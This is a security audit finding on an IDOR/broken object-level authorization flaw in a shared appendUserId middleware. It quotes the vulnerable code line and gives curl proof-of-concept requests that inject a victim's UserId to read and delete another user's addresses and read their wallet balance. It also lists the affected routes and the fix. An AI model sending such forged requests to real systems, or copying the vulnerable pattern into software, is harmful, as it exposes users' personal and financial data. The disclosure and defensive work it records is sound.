# Finding: IDOR / Broken Object-Level Authorization via User-Controlled `UserId`

**Severity:** High
**CVSS v3.1:** 8.1 (`CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:U/C:H/I:H/A:N`)
**CWE:** CWE-639 — Authorization Bypass Through User-Controlled Key (IDOR / BOLA)
**Related:** OWASP A01:2021 — Broken Access Control · API1:2023 — Broken Object-Level Authorization
**Affected endpoint:** Routes gated by `appendUserId()`; demonstrated via `GET /api/Addresss/:id`
**Affected component (white-box):** `lib/insecurity.ts` → `appendUserId` (line 187; vulnerable line 195); compiled `build/lib/insecurity.js` line 215. Sinks: `routes/address.ts:18,29`, `routes/wallet.ts:12,24,27`.

## Description

Ownership for all object-scoped routes is resolved once, in a **shared** middleware,
`appendUserId()`. The vulnerable version resolves the owner from a **client-supplied**
`req.body.UserId` whenever one is present, and only falls back to the token identity when it is
absent:

```ts
// VULNERABLE (lib/insecurity.ts:195)
req.body.UserId = req.body.UserId ?? authenticatedUsers.tokenMap[utils.jwtFrom(req)].data.id
//                └─ attacker-controlled value wins ─┘   └─ used only if none supplied ─┘
```

Every downstream route then queries `where { ..., UserId: req.body.UserId }`. Because the
attacker controls that key, a logged-in customer can set it to **any other user's id** and operate
on that user's objects. The flaw lives in the shared resolver, so one line exposes the entire
object-data surface at once (horizontal account-data takeover). Legitimate frontend clients never
send a `UserId`, so normal use is unaffected.

## Proof of Concept

**Setup — two customers.** Register an attacker and a victim; as the victim add an address and note
the victim's **user id** (`VICTIM_ID`) and **address id** (`VICTIM_ADDR_ID`) from the
`GET /api/Addresss` response (`id` and `UserId` columns).

**Baseline (control) — no injection is correctly blocked.** As the attacker, request the victim's
address *without* a body `UserId`; `appendUserId` falls back to the attacker's own id and the row
does not match:

```bash
curl -s -X GET http://localhost:3000/api/Addresss/<VICTIM_ADDR_ID> \
  -H "Authorization: Bearer <ATTACKER_TOKEN>"
# -> {"status":"error","data":"Malicious activity detected."}
```

**Exploit — inject the victim's `UserId`.** Same attacker token, same URL; the only change is the
injected body field:

```bash
curl -s -X GET http://localhost:3000/api/Addresss/<VICTIM_ADDR_ID> \
  -H "Authorization: Bearer <ATTACKER_TOKEN>" \
  -H "Content-Type: application/json" \
  -d '{"UserId":<VICTIM_ID>}'
```

The query becomes `where { id = <VICTIM_ADDR_ID> AND UserId = <VICTIM_ID> }` → it matches, and the
response returns the **victim's** full address (name, mobile number, zip, street, city, state,
country) even though the request was authenticated as the attacker. **CWE-639 confirmed.**

> **Transport note.** `appendUserId` reads `req.body.UserId`, so the `UserId` must travel in a JSON
> request body (`Content-Type: application/json`). Browsers forbid a body on `GET fetch`, so the
> read PoC uses `curl -X GET … -d` (or an intercepting proxy). Body-carrying methods such as
> `DELETE` reproduce directly from the browser console.

**Integrity / financial variants (same injection):**

```bash
# Delete the victim's address (DELETE accepts a body)
curl -s -X DELETE http://localhost:3000/api/Addresss/<VICTIM_ADDR_ID> \
  -H "Authorization: Bearer <ATTACKER_TOKEN>" -H "Content-Type: application/json" \
  -d '{"UserId":<VICTIM_ID>}'

# Read the victim's wallet balance
curl -s -X GET http://localhost:3000/rest/wallet/balance \
  -H "Authorization: Bearer <ATTACKER_TOKEN>" -H "Content-Type: application/json" \
  -d '{"UserId":<VICTIM_ID>}'
```

See `CWE-639_Reproduction_Steps.md` in this folder for the full end-to-end walkthrough, including a
browser-console variant.

## Blast radius (why the fix belongs in the shared resolver)

`appendUserId()` is middleware on all of the following; each then trusts `req.body.UserId`:

| Route handler (file) | Exposed with a forged `UserId` |
|---|---|
| `routes/address.ts` (Addresss) | read + delete any user's addresses |
| `routes/payment.ts` (Cards) | read + delete any user's saved cards |
| `routes/wallet.ts` | read + credit any user's wallet |
| `routes/order.ts` (checkout) | charge / credit any user's wallet |
| `routes/memory.ts`, `routes/dataExport.ts` | read any user's memories + full data export |
| `routes/deluxe.ts` | pay for deluxe from any user's wallet |
| `routes/basketItems.ts` / `routes/basket.ts` | operate on a basket scoped to the forged `UserId` |

Fixing one route (e.g. re-deriving the id inside `payment.ts`) leaves the other routes exploitable,
because they all consume the value written by the **shared** `appendUserId`. The complete fix is in
`appendUserId()` itself.

## Impact

- **Horizontal account-data takeover** — act on any user's objects by supplying their `UserId`; no
  admin role required, only a valid customer account.
- **PII exposure** — read any user's addresses (name, phone, full postal address), saved payment-card
  metadata, and memories; export another user's complete data archive.
- **Financial loss** — read, credit, or drain any user's wallet; purchase deluxe from a victim's balance.
- **Data integrity loss** — delete other users' addresses and cards.
- **Scale** — a single shared-middleware flaw exposes the whole account-data surface at once.

**Scope note.** Object-level (horizontal) only — not role/admin escalation. Legitimate clients never
send `UserId`, so normal use is unaffected and the exploit requires an authenticated session (hence
`PR:L`).
